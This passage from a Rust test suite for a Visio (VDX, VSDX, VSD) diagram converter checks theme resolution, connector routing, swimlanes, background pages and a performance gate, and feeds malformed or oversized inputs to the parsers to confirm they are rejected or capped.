            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><Geom IX="0"><SplineStart><X>0</X><Y>0</Y><A>0</A><B>0</B><C>1</C><D>99</D></SplineStart></Geom></Shape></Shapes></Page></Pages></VisioDocument>"#,
        ];
        for (i, c) in cases.iter().enumerate() {
            if vdx::read(c.as_bytes()).is_ok() {
                return Err(format!("VDX malformed curve case {i} was accepted"));
            }
        }
        Ok(())
    });

    // 33. VDX adversarial: NaN/Inf cells rejected & extreme finite 1e308 floats clamped
    r.run("vdx-adversarial-nan-inf-and-extreme-floats", || {
        for bad in ["NaN", "Inf", "-Inf", "Infinity", "-Infinity", "1e9999"] {
            let xml = format!(
                r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><XForm><PinX>{bad}</PinX></XForm></Shape></Shapes></Page></Pages></VisioDocument>"#
            );
            if vdx::read(xml.as_bytes()).is_ok() {
                return Err(format!("VDX non-finite '{bad}' was accepted"));
            }
        }
        let extreme = br#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><Line><LineWeight>1e308</LineWeight></Line><Char IX="0"><Size>1e308</Size></Char><Para IX="0"><SpBefore>1e308</SpBefore><SpAfter>1e308</SpAfter></Para></Shape></Shapes></Page></Pages></VisioDocument>"#;
        let (doc, _) = vdx::read(extreme).map_err(|e| e.to_string())?;
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&native).map_err(|e| e.to_string())?;
        Ok(())
    });

    // 34. VDX adversarial: >32 nested groups rejected & duplicate u32::MAX Shape ID terminates
    r.run("vdx-adversarial-deep-groups-and-u32max-ids", || {
        let mut deep = String::from(r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes>"#);
        for i in 1..=40 {
            deep.push_str(&format!(r#"<Shape ID="{i}" Type="Group"><Shapes>"#));
        }
        for _ in 1..=40 {
            deep.push_str("</Shapes></Shape>");
        }
        deep.push_str("</Shapes></Page></Pages></VisioDocument>");
        if vdx::read(deep.as_bytes()).is_ok() {
            return Err("VDX 40-deep nested groups were accepted".into());
        }

        let dup = br#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="4294967295"/><Shape ID="4294967295"/><Shape ID="1"/></Shapes></Page></Pages></VisioDocument>"#;
        let (doc, _) = vdx::read(dup).map_err(|e| e.to_string())?;
        if doc.pages[0].shapes.len() != 3 {
            return Err("VDX duplicate u32::MAX shape count mismatch".into());
        }
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&native).map_err(|e| e.to_string())?;
        Ok(())
    });

    // 35. VDX adversarial: truncated XML sweep, oversized formula/text refused, launch::unprotect skips probe
    r.run("vdx-adversarial-truncated-xml-oversized-text-formula-unprotect", || {
        let sample = br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><XForm><PinX>2</PinX></XForm><Text>Hello</Text></Shape></Shapes></Page></Pages></VisioDocument>"#;
        for cut in (0..sample.len()).step_by(7) {
            let _ = vdx::read(&sample[..cut]);
        }
        let big_f = "1+".repeat(2500) + "1";
        let f_xml = format!(
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><XForm><PinX F="{big_f}">1</PinX></XForm></Shape></Shapes></Page></Pages></VisioDocument>"#
        );
        if vdx::read(f_xml.as_bytes()).is_ok() {
            return Err("VDX oversized formula (>4096 bytes) was accepted".into());
        }
        let big_t = "A".repeat(300 * 1024);
        let t_xml = format!(
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><Text>{big_t}</Text></Shape></Shapes></Page></Pages></VisioDocument>"#
        );
        if vdx::read(t_xml.as_bytes()).is_ok() {
            return Err("VDX oversized text (>256 KiB) was accepted".into());
        }
        let unp = launch::unprotect("vdx", sample.to_vec(), None)?;
        if unp != sample {
            return Err("launch::unprotect mutated plain VDX bytes".into());
        }
        Ok(())
    });

    // 36. VSDX DrawingML theme resolution (accent1..accent6, FillColor/LineColor/FontColor/BackgroundColor, THEMEGUARD, fonts)
    r.run("vsdx-drawingml-theme-resolution-all-slots-and-fonts", || {
        let theme_xml = br#"<?xml version="1.0"?><a:theme xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" name="OceanTheme"><a:themeElements><a:clrScheme name="Ocean"><a:dk1><a:srgbClr val="0F172A"/></a:dk1><a:lt1><a:srgbClr val="F8FAFC"/></a:lt1><a:dk2><a:srgbClr val="1E293B"/></a:dk2><a:lt2><a:srgbClr val="E2E8F0"/></a:lt2><a:accent1><a:srgbClr val="0284C7"/></a:accent1><a:accent2><a:srgbClr val="E11D48"/></a:accent2><a:accent3><a:srgbClr val="16A34A"/></a:accent3><a:accent4><a:srgbClr val="CA8A04"/></a:accent4><a:accent5><a:srgbClr val="7C3AED"/></a:accent5><a:accent6><a:srgbClr val="0D9488"/></a:accent6><a:hlink><a:srgbClr val="2563EB"/></a:hlink><a:folHlink><a:srgbClr val="9333EA"/></a:folHlink></a:clrScheme><a:fontScheme name="OceanFonts"><a:majorFont><a:latin typeface="IBM Plex Serif"/></a:majorFont><a:minorFont><a:latin typeface="IBM Plex Sans"/></a:minorFont></a:fontScheme></a:themeElements></a:theme>"#;
        let page_xml = br##"<?xml version="1.0"?><PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>
            <Shape ID="1" Name="DefaultTheme">
                <Cell N="FillPattern" V="1"/>
                <Cell N="FillForegnd" V="0" F="THEMEGUARD(THEMEVAL(&quot;FillColor&quot;,0))"/>
                <Cell N="FillBkgnd" V="1" F="THEMEVAL(&quot;BackgroundColor&quot;)"/>
                <Cell N="LineColor" V="0" F="THEMEVAL(&quot;LineColor&quot;,0)"/>
                <Section N="Character"><Row IX="0"><Cell N="Font" V="0" F="THEMEVAL(&quot;MajorFont&quot;)"/><Cell N="Color" V="0" F="THEMEGUARD(THEMEVAL(&quot;FontColor&quot;))"/></Row></Section>
                <Text>Title</Text>
            </Shape>
            <Shape ID="2" Name="Accent1"><Cell N="FillPattern" V="1"/><Cell N="FillForegnd" V="#000000" F="THEMEVAL(&quot;AccentColor1&quot;)"/></Shape>
            <Shape ID="3" Name="Accent2"><Cell N="FillPattern" V="1"/><Cell N="FillForegnd" V="#000000" F="THEMEVAL(&quot;AccentColor2&quot;)"/></Shape>
            <Shape ID="4" Name="Accent3"><Cell N="FillPattern" V="1"/><Cell N="FillForegnd" V="#000000" F="THEMEVAL(&quot;AccentColor3&quot;)"/></Shape>
            <Shape ID="5" Name="Accent4"><Cell N="FillPattern" V="1"/><Cell N="FillForegnd" V="#000000" F="THEMEVAL(&quot;AccentColor4&quot;)"/></Shape>
            <Shape ID="6" Name="Accent5"><Cell N="FillPattern" V="1"/><Cell N="FillForegnd" V="#000000" F="THEMEVAL(&quot;AccentColor5&quot;)"/></Shape>
            <Shape ID="7" Name="Accent6"><Cell N="FillPattern" V="1"/><Cell N="FillForegnd" V="#000000" F="THEMEVAL(&quot;AccentColor6&quot;)"/></Shape>
        </Shapes></PageContents>"##;
        let pkg = minimal_pkg(&[
            ("[Content_Types].xml", br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.main+xml"/></Types>"#),
            ("_rels/.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#),
            ("visio/_rels/document.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/theme" Target="theme/theme1.xml"/><Relationship Id="rId2" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/></Relationships>"#),
            ("visio/theme/theme1.xml", theme_xml),
            ("visio/pages/pages.xml", br#"<?xml version="1.0"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="P1"><Rel r:id="rId1"/></Page></Pages>"#),
            ("visio/pages/_rels/pages.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#),
            ("visio/pages/page1.xml", page_xml),
        ]);
        let (doc, _) = vsdx::read(&pkg).map_err(|e| e.to_string())?;
        let p = &doc.pages[0];
        let s1 = p.shape(1).ok_or("shape 1")?;
        if s1.style.fill != Some(Fill::Solid(Color::rgb(0x02, 0x84, 0xC7))) {
            return Err(format!("FillColor mismatch: {:?}", s1.style.fill));
        }
        if s1.style.stroke.as_ref().and_then(|s| s.color) != Some(Color::rgb(0x1E, 0x29, 0x3B)) {
            return Err(format!("LineColor mismatch: {:?}", s1.style.stroke));
        }
        if s1.text.char_styles[0].color != Color::rgb(0x0F, 0x17, 0x2A) || s1.text.char_styles[0].font != "IBM Plex Serif" {
            return Err(format!("FontColor/MajorFont mismatch: {:?}", s1.text.char_styles[0]));
        }
        let expected_accents = [
            (2, Color::rgb(0x02, 0x84, 0xC7)),
            (3, Color::rgb(0xE1, 0x1D, 0x48)),
            (4, Color::rgb(0x16, 0xA3, 0x4A)),
            (5, Color::rgb(0xCA, 0x8A, 0x04)),
            (6, Color::rgb(0x7C, 0x3A, 0xED)),
            (7, Color::rgb(0x0D, 0x94, 0x88)),
        ];
        for (sid, want) in expected_accents {
            let sh = p.shape(sid).ok_or("missing accent shape")?;
            if sh.style.fill != Some(Fill::Solid(want)) {
                return Err(format!("shape {sid} accent mismatch: got {:?}, want {want:?}", sh.style.fill));
            }
        }
        // Round-trip preserves original THEMEGUARD/THEMEVAL formulas!
        let rt_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
        let (rt, _) = vsdx::read(&rt_bytes).map_err(|e| e.to_string())?;
        let rt_s1 = rt.pages[0].shape(1).ok_or("rt s1")?;
        if rt_s1.cells.get("FillForegnd").and_then(|c| c.formula.as_deref()) != Some("THEMEGUARD(THEMEVAL(\"FillColor\",0))") {
            return Err("THEMEGUARD formula lost on round-trip".into());
        }
        Ok(())
    });

    // 37. VSDX _WALKGLUE / PAR(PNT(...)) / BEGTRIGGER / ENDTRIGGER + Control waypoints + router
    r.run("vsdx-walkglue-par-pnt-triggers-and-control-waypoints", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let page_xml = r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>
            <Shape ID="1" Name="Source"><Cell N="PinX" V="2"/><Cell N="PinY" V="5"/><Cell N="Width" V="2"/><Cell N="Height" V="1"/>
                <Section N="Connection"><Row IX="0"><Cell N="X" V="2"/><Cell N="Y" V="0.5"/><Cell N="DirX" V="1"/><Cell N="DirY" V="0"/></Row></Section>
            </Shape>
            <Shape ID="2" Name="Target"><Cell N="PinX" V="9"/><Cell N="PinY" V="5"/><Cell N="Width" V="2"/><Cell N="Height" V="1"/></Shape>
            <Shape ID="3" Name="Connector">
                <Cell N="BeginX" V="3" U="IN" F="PAR(PNT(Sheet.1!Connections.X1,Sheet.1!Connections.Y1))"/>
                <Cell N="BeginY" V="5" U="IN" F="PAR(PNT(Sheet.1!Connections.X1,Sheet.1!Connections.Y1))"/>
                <Cell N="EndX" V="8" U="IN" F="_WALKGLUE(EndTrigger,BegTrigger,WalkPreference)"/>
                <Cell N="EndY" V="5" U="IN" F="_WALKGLUE(EndTrigger,BegTrigger,WalkPreference)"/>
                <Cell N="EndTrigger" V="2" F="_XFTRIGGER(Sheet.2!EventXFMod)"/>
                <Cell N="ObjType" V="2"/>
                <Section N="Control">
                    <Row N="TextPosition"><Cell N="X" V="2.5"/><Cell N="Y" V="0.2"/></Row>
                    <Row N="Bend1"><Cell N="X" V="2.5"/><Cell N="Y" V="1.2"/></Row>
                </Section>
            </Shape>
        </Shapes></PageContents>"#;
        let pkg = wrap_single_page(doc_xml, page_xml, None);
        let (doc, _) = vsdx::read(&pkg).map_err(|e| e.to_string())?;
        let p = &doc.pages[0];
        if p.connects.len() != 2 {
            return Err(format!("expected 2 inferred connects, got {}", p.connects.len()));
        }
        let conn = p.shape(3).ok_or("conn 3")?;
        let wps = manual_waypoints(conn);
        if wps.len() != 1 || (wps[0].0 - 5.5).abs() > 1e-4 || (wps[0].1 - 6.2).abs() > 1e-4 {
            return Err(format!("unexpected control waypoints: {wps:?}"));
        }
        let routed = route_connector(p, 3, &RouteOptions::default()).ok_or("route_connector failed")?;
        if routed.len() < 3 {
            return Err(format!("expected waypoint route >=3 pts, got {}", routed.len()));
        }
        // Round-trip preserves untouched F/U on BeginX/EndX/EndTrigger.
        let rt_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
        let (rt, _) = vsdx::read(&rt_bytes).map_err(|e| e.to_string())?;
        let rt_c = rt.pages[0].shape(3).ok_or("rt conn 3")?;
        if rt_c.cells.get("EndX").and_then(|c| c.formula.as_deref()) != Some("_WALKGLUE(EndTrigger,BegTrigger,WalkPreference)") {
            return Err("_WALKGLUE formula lost on round-trip".into());
        }
        Ok(())
    });

    // 38. VSDX rotated nested swimlane groups + flipped text round-trip & draw
    r.run("vsdx-rotated-nested-swimlane-groups", || {
        let mut doc = Diagram::new();
        let mut page = Page::new(1, "CrossFunctional");
        page.width_in = 14.0;
        page.height_in = 10.0;

        let mut pool = Shape::new_rect(1, 1.0, 2.0, 11.0, 6.0);
        pool.kind = ShapeKind::Group;
        pool.xform.angle = 0.08; // slight rotation
        pool.structure.kind = StructureKind::Swimlane { horizontal: true, header_in: 0.6 };
        pool.children = vec![2, 3];

        let mut lane1 = Shape::new_rect(2, 0.5, 3.0, 10.0, 2.5);
        lane1.kind = ShapeKind::Group;
        lane1.children = vec![4];
        lane1.text = ShapeText::plain("Lane Alpha");

        let mut lane2 = Shape::new_rect(3, 0.5, 0.2, 10.0, 2.5);
        lane2.text = ShapeText::plain("Lane Beta");

        let mut task = Shape::new_rect(4, 1.0, 0.5, 2.2, 1.2);
        task.xform.angle = std::f64::consts::FRAC_PI_6;
        task.xform.flip_x = true;
        task.text = ShapeText::plain("Rotated Flipped Task");

        page.add_shape(pool);
        page.shapes.push(lane1);
        page.shapes.push(lane2);
        page.shapes.push(task);
        page.shapes.sort_by_key(|s| s.id);
        doc.pages = vec![page];

        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
        let (rt, _) = vsdx::read(&vsdx_bytes).map_err(|e| e.to_string())?;
        let p = &rt.pages[0];
        let rt_pool = p.shape(1).ok_or("pool 1")?;
        if !matches!(rt_pool.structure.kind, StructureKind::Swimlane { horizontal: true, .. }) {
            return Err(format!("swimlane structure lost: {:?}", rt_pool.structure.kind));
        }
        let rt_task = p.shape(4).ok_or("task 4")?;
        if !rt_task.xform.flip_x || (rt_task.xform.angle - std::f64::consts::FRAC_PI_6).abs() > 1e-6 {
            return Err("nested task rotation/flip lost".into());
        }
        let items = draw_page(&rt, 0, &StubFonts, &DrawOptions::default());
        if items.len() < 4 {
            return Err(format!("expected >= 4 draw items for nested swimlane, got {}", items.len()));
        }
        Ok(())
    });

    // 39. VSDX multi-page background compositing chain (FG -> BG1 -> BG2)
    r.run("vsdx-multipage-background-compositing", || {
        let mut doc = Diagram::new();
        let mut bg2 = Page::new(3, "BaseGridBG");
        bg2.is_background = true;
        let mut bg2_sh = Shape::new_rect(300, 0.25, 0.25, 10.5, 8.0);
        bg2_sh.style.fill = Some(Fill::Solid(Color::rgb(0xF1, 0xF5, 0xF9)));
        bg2.add_shape(bg2_sh);

        let mut bg1 = Page::new(2, "TitleBlockBG");
        bg1.is_background = true;
        bg1.back_page = Some(3);
        let mut bg1_sh = Shape::new_rect(200, 0.5, 0.5, 10.0, 0.8);
        bg1_sh.text = ShapeText::plain("CONFIDENTIAL");
        bg1.add_shape(bg1_sh);

        let mut fg = Page::new(1, "SystemView");
        fg.back_page = Some(2);
        let mut fg_sh = Shape::new_rect(100, 3.0, 4.0, 3.0, 1.5);
        fg_sh.text = ShapeText::plain("Core Service");
        fg.add_shape(fg_sh);

        doc.pages = vec![fg, bg1, bg2];
        let bytes = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;
        let (rt, _) = vsdx::read(&bytes).map_err(|e| e.to_string())?;
        if rt.page(1).and_then(|p| p.back_page) != Some(2) || rt.page(2).and_then(|p| p.back_page) != Some(3) {
            return Err("chained BackPage references lost".into());
        }
        let items = draw_page(&rt, 0, &StubFonts, &DrawOptions::default());
        if items.len() < 5 {
            return Err(format!("expected composited background + foreground draw items, got {}", items.len()));
        }
        Ok(())
    });

    // 40. Scale & performance gate (§8): 1,000-shape, 500-connector .vsdx conversion < 1.5 s in release mode
    r.run("vsdx-scale-1000-shapes-500-connectors-perf-gate", || {
        let mut doc = Diagram::new();
        doc.title = "1000-Shape Scale Benchmark".into();
        let mut page = Page::new(1, "ScalePage");
        page.width_in = 80.0;
        page.height_in = 60.0;
        page.layers.push(Layer { id: 0, name: "Nodes".into(), ..Default::default() });
        page.layers.push(Layer { id: 1, name: "Connectors".into(), ..Default::default() });

        // 1,000 2D nodes on a 40 x 25 grid.
        for i in 0..1_000u32 {
            let sid = i + 1;
            let col = (i % 40) as f64;
            let row = (i / 40) as f64;
            let mut sh = Shape::new_rect(sid, 1.0 + col * 1.9, 1.0 + row * 2.2, 1.4, 0.9);
            sh.name = format!("Node_{sid}");
            sh.layer_members = vec![0];
            sh.text = ShapeText::plain(format!("N{sid}"));
            sh.properties.push(ShapeProperty {
                name: "Zone".into(),
                label: "Zone".into(),
                value: format!("z{}", i % 8),
                ..Default::default()
            });
            page.shapes.push(sh);
            page.top_level.push(sid);
        }
        // 500 1D connectors gluing adjacent nodes.
        for c in 0..500u32 {
            let cid = 1_001 + c;
            let from_node = (c * 2) + 1;
            let to_node = (c * 2) + 2;
            let bx = 1.0 + ((from_node - 1) % 40) as f64 * 1.9 + 1.4;
            let by = 1.0 + ((from_node - 1) / 40) as f64 * 2.2 + 0.45;
            let ex = 1.0 + ((to_node - 1) % 40) as f64 * 1.9;
            let ey = 1.0 + ((to_node - 1) / 40) as f64 * 2.2 + 0.45;
            let mut conn = Shape::new_connector(cid, bx, by, ex, ey);
            conn.layer_members = vec![1];
            page.shapes.push(conn);
            page.top_level.push(cid);
            page.connects.push(Connect {
                from_sheet: cid,
                from_cell: "BeginX".into(),
                from_part: FROM_PART_BEGIN,
                to_sheet: from_node,
                to_cell: "PinX".into(),
                to_part: TO_PART_WHOLE_SHAPE,
            });
            page.connects.push(Connect {
                from_sheet: cid,
                from_cell: "EndX".into(),
                from_part: FROM_PART_END,
                to_sheet: to_node,
                to_cell: "PinX".into(),
                to_part: TO_PART_WHOLE_SHAPE,
            });
        }
        doc.pages = vec![page];

        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| e.to_string())?;

        // Measure `vsdx::read` + native `.odiagram` encoding (exact converter worker pipeline).
        let t0 = Instant::now();
        let (parsed, loaded) = vsdx::read(&vsdx_bytes).map_err(|e| e.to_string())?;
        let t_read = t0.elapsed();
        let native = write_diagram(&parsed, None).map_err(|e| e.to_string())?;
        let t_total = t0.elapsed();

        if loaded.shapes != 1_500 || parsed.pages[0].connects.len() != 1_000 {
            return Err(format!(
                "scale counts mismatch: shapes={}, connects={}",
                loaded.shapes,
                parsed.pages[0].connects.len()
            ));
        }
        let _ = read_diagram(&native).map_err(|e| e.to_string())?;

        println!(
            "    [BENCH] 1,000-shape + 500-connector .vsdx ({} KB): vsdx::read={:.1} ms, +odiagram={:.1} ms",
            vsdx_bytes.len() / 1024,
            t_read.as_secs_f64() * 1000.0,
            t_total.as_secs_f64() * 1000.0
        );
        #[cfg(not(debug_assertions))]
        if t_total > Duration::from_millis(1_500) {
            return Err(format!(
                "release 1,000-shape 500-connector .vsdx conversion took {:.1} ms (> 1500 ms §8 gate)",
                t_total.as_secs_f64() * 1000.0
            ));
        }
        Ok(())
    });

    // 41. Security-verifier-2 Wave 2 regressions (Must-fix #1–#4, Should-fix #5)
    r.run("vdx-vsdx-security-verifier-2-regressions-1-to-5", || {
        // #1: 1,024-byte User key in VDX (DocumentSheet + Shape) and VSDX must stay <= MAX_NAME_BYTES (1024) on .odiagram round-trip.
        let long_u = "U".repeat(1_024);
        let vdx_long_user = format!(
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><DocumentSheet><User NameU="{long_u}"><Value>docval</Value></User></DocumentSheet><Pages><Page ID="1"><Shapes><Shape ID="1"><User NameU="{long_u}"><Value>shval</Value></User></Shape></Shapes></Page></Pages></VisioDocument>"#
        );
        let (doc_u, _) = vdx::read(vdx_long_user.as_bytes()).map_err(|e| format!("vdx long user: {e}"))?;
        let nat_u = write_diagram(&doc_u, None).map_err(|e| format!("write vdx long user: {e}"))?;
        let _ = read_diagram(&nat_u).map_err(|e| format!("read vdx long user: {e}"))?;

        let vsdx_long_user = wrap_single_page(
            r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            &format!(
                r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Section N="User"><Row N="{long_u}"><Cell N="Value" V="ok" U="STR"/></Row></Section></Shape></Shapes></PageContents>"#
            ),
            None,
        );
        let (doc_vu, _) = vsdx::read(&vsdx_long_user).map_err(|e| format!("vsdx long user: {e}"))?;
        let nat_vu = write_diagram(&doc_vu, None).map_err(|e| format!("write vsdx long user: {e}"))?;
        let _ = read_diagram(&nat_vu).map_err(|e| format!("read vsdx long user: {e}"))?;

        // #2a & #2b: 1,024-cell connector + Control handle, and 64x 1e308 Control waypoints -> clean .odiagram round-trip.
        let mut full_cells_xml = String::from(
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Cell N="BeginX" V="0"/><Cell N="BeginY" V="0"/><Cell N="EndX" V="4"/><Cell N="EndY" V="0"/><Section N="User">"#,
        );
        for i in 0..1_024 {
            full_cells_xml.push_str(&format!(r#"<Row N="k{i}"><Cell N="Value" V="1"/></Row>"#));
        }
        full_cells_xml.push_str(r#"</Section><Section N="Control"><Row N="WP1"><Cell N="X" V="2"/><Cell N="Y" V="1"/></Row></Section></Shape><Shape ID="2"><Cell N="BeginX" V="0"/><Cell N="BeginY" V="0"/><Cell N="EndX" V="4"/><Cell N="EndY" V="0"/><Section N="Control">"#);
        for i in 0..64 {
            full_cells_xml.push_str(&format!(r#"<Row N="W{i}"><Cell N="X" V="1e308"/><Cell N="Y" V="1e308"/></Row>"#));
        }
        full_cells_xml.push_str(r#"</Section></Shape></Shapes></PageContents>"#);
        let pkg_wp = wrap_single_page(
            r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            &full_cells_xml,
            None,
        );
        let (doc_wp, loaded_wp) = vsdx::read(&pkg_wp).map_err(|e| format!("vsdx ctrl cap: {e}"))?;
        if !loaded_wp.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped for 1024-cell connector Control waypoint".into());
        }
        let nat_wp = write_diagram(&doc_wp, None).map_err(|e| format!("write ctrl cap: {e}"))?;
        let _ = read_diagram(&nat_wp).map_err(|e| format!("read ctrl cap: {e}"))?;

        // #3: Dual <Text> elements totaling > 256 KiB on one <Shape> refused cleanly.
        let chunk_200k = "T".repeat(200 * 1024);
        let dual_text_vdx = format!(
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><Text>{chunk_200k}</Text><Text>{chunk_200k}</Text></Shape></Shapes></Page></Pages></VisioDocument>"#
        );
        if vdx::read(dual_text_vdx.as_bytes()).is_ok() {
            return Err("VDX dual <Text> totaling 400 KiB (>256 KiB) was accepted".into());
        }

        // #4: 6,000 duplicate Shape ID="1" elements resolve in amortized O(N) without quadratic stall.
        let mut dup_vdx = String::from(r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes>"#);
        let mut dup_vsdx = String::from(r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>"#);
        for _ in 0..6_000 {
            dup_vdx.push_str(r#"<Shape ID="1"/>"#);
            dup_vsdx.push_str(r#"<Shape ID="1"/>"#);
        }
        dup_vdx.push_str("</Shapes></Page></Pages></VisioDocument>");
        dup_vsdx.push_str("</Shapes></PageContents>");
        let (doc_d1, _) = vdx::read(dup_vdx.as_bytes()).map_err(|e| format!("dup vdx: {e}"))?;
        if doc_d1.pages[0].shapes.len() != 6_000 {
            return Err("dup vdx shape count mismatch".into());
        }
        let pkg_d2 = wrap_single_page(
            r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            &dup_vsdx,
            None,
        );
        let (doc_d2, _) = vsdx::read(&pkg_d2).map_err(|e| format!("dup vsdx: {e}"))?;
        if doc_d2.pages[0].shapes.len() != 6_000 {
            return Err("dup vsdx shape count mismatch".into());
        }
        let nat_d1 = write_diagram(&doc_d1, None).map_err(|e| format!("write dup vdx: {e}"))?;
        let _ = read_diagram(&nat_d1).map_err(|e| format!("read dup vdx: {e}"))?;

        // #5: VDX <VBProjectData>, <DataConnections>, and <DataRecordSets> emit Kind::Inert notes & discard VBA body during streaming.
        let vba_blob = "QUFB".repeat(50_000);
        let active_vdx = format!(
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><VBProjectData>{vba_blob}</VBProjectData><DataConnections><DataConnection ID="1"/></DataConnections><DataRecordSets><DataRecordSet ID="1"/></DataRecordSets><Pages><Page ID="1"><Shapes><Shape ID="1"/></Shapes></Page></Pages></VisioDocument>"#
        );
        let (doc_act, loaded_act) = vdx::read(active_vdx.as_bytes()).map_err(|e| format!("active vdx: {e}"))?;
        let lines = loaded_act.report.lines();
        if !lines.iter().any(|l| l.starts_with("inert\t") && l.contains("VBA")) {
            return Err(format!("missing Kind::Inert for <VBProjectData>: {lines:?}"));
        }
        if !lines.iter().any(|l| l.starts_with("inert\t") && l.contains("data connections")) {
            return Err(format!("missing Kind::Inert for <DataConnections>/<DataRecordSets>: {lines:?}"));
        }
        let nat_act = write_diagram(&doc_act, None).map_err(|e| format!("write active vdx: {e}"))?;
        let _ = read_diagram(&nat_act).map_err(|e| format!("read active vdx: {e}"))?;
        Ok(())
    });

    // 42. Synthetic VSD v11 (compressed & uncompressed): multi-page, StyleSheets, Masters, Groups,
    // all geometry rows, 1D glued connectors, layers, colors, FaceNames, UTF-16LE text + CharIX/ParaIX, Prop, SummaryInfo
    r.run("vsd-v11-compressed-and-uncompressed-multipage-geom-glue-text-props", || {
        for compressed in [false, true] {
            let bytes = build_rich_vsd(vsd::VSD_VERSION_11, compressed);
            let (doc, loaded) = vsd::read(&bytes)
                .map_err(|e| format!("v11 (compressed={compressed}) read failed: {e}"))?;
            if loaded.version != 11 {
                return Err(format!("expected version 11, got {}", loaded.version));
            }
            if doc.title != "Wave3 Binary VSD Architecture" {
                return Err(format!("title mismatch: {:?}", doc.title));
            }
            if doc.pages.len() != 2 || doc.masters.len() != 1 || doc.style_sheets.len() != 2 {
                return Err(format!(
                    "counts mismatch: pages={}, masters={}, styles={}",
                    doc.pages.len(),
                    doc.masters.len(),
                    doc.style_sheets.len()
                ));
            }
            if doc.palette.get(2) != Some(&0x2563EB) {
                return Err(format!("palette[2] mismatch: {:?}", doc.palette.get(2)));
            }
            if doc.face_names.len() != 2 || doc.face_names[0] != "IBM Plex Sans" {
                return Err(format!("face_names mismatch: {:?}", doc.face_names));
            }
            let p1 = doc.page(1).ok_or("missing page 1")?;
            if p1.back_page != Some(2) || (p1.width_in - 14.0).abs() > 1e-6 || (p1.height_in - 10.0).abs() > 1e-6 {
                return Err("page 1 props/back_page mismatch".into());
            }
            if p1.layers.len() != 2 || p1.connects.len() != 2 {
                return Err(format!(
                    "layers/connects mismatch: layers={}, connects={}",
                    p1.layers.len(),
                    p1.connects.len()
                ));
            }
            let s1 = p1.shape(1).ok_or("missing shape 1")?;
            if s1.text.plain_string() != "Edge Café Node" {
                return Err(format!("UTF-16LE text mismatch: {:?}", s1.text.plain_string()));
            }
            if s1.text.runs.len() < 2 || !s1.text.char_styles[0].bold || !s1.text.char_styles[1].italic {
                return Err(format!("CharIX/ParaIX runs mismatch: {:?}", s1.text));
            }
            if s1.geoms.is_empty() || s1.geoms[0].rows.len() != 11 {
                return Err(format!("geometry rows mismatch: {:?}", s1.geoms));
            }
            if s1.properties.len() != 1 || s1.properties[0].value != "Primary" {
                return Err(format!("Prop mismatch: {:?}", s1.properties));
            }
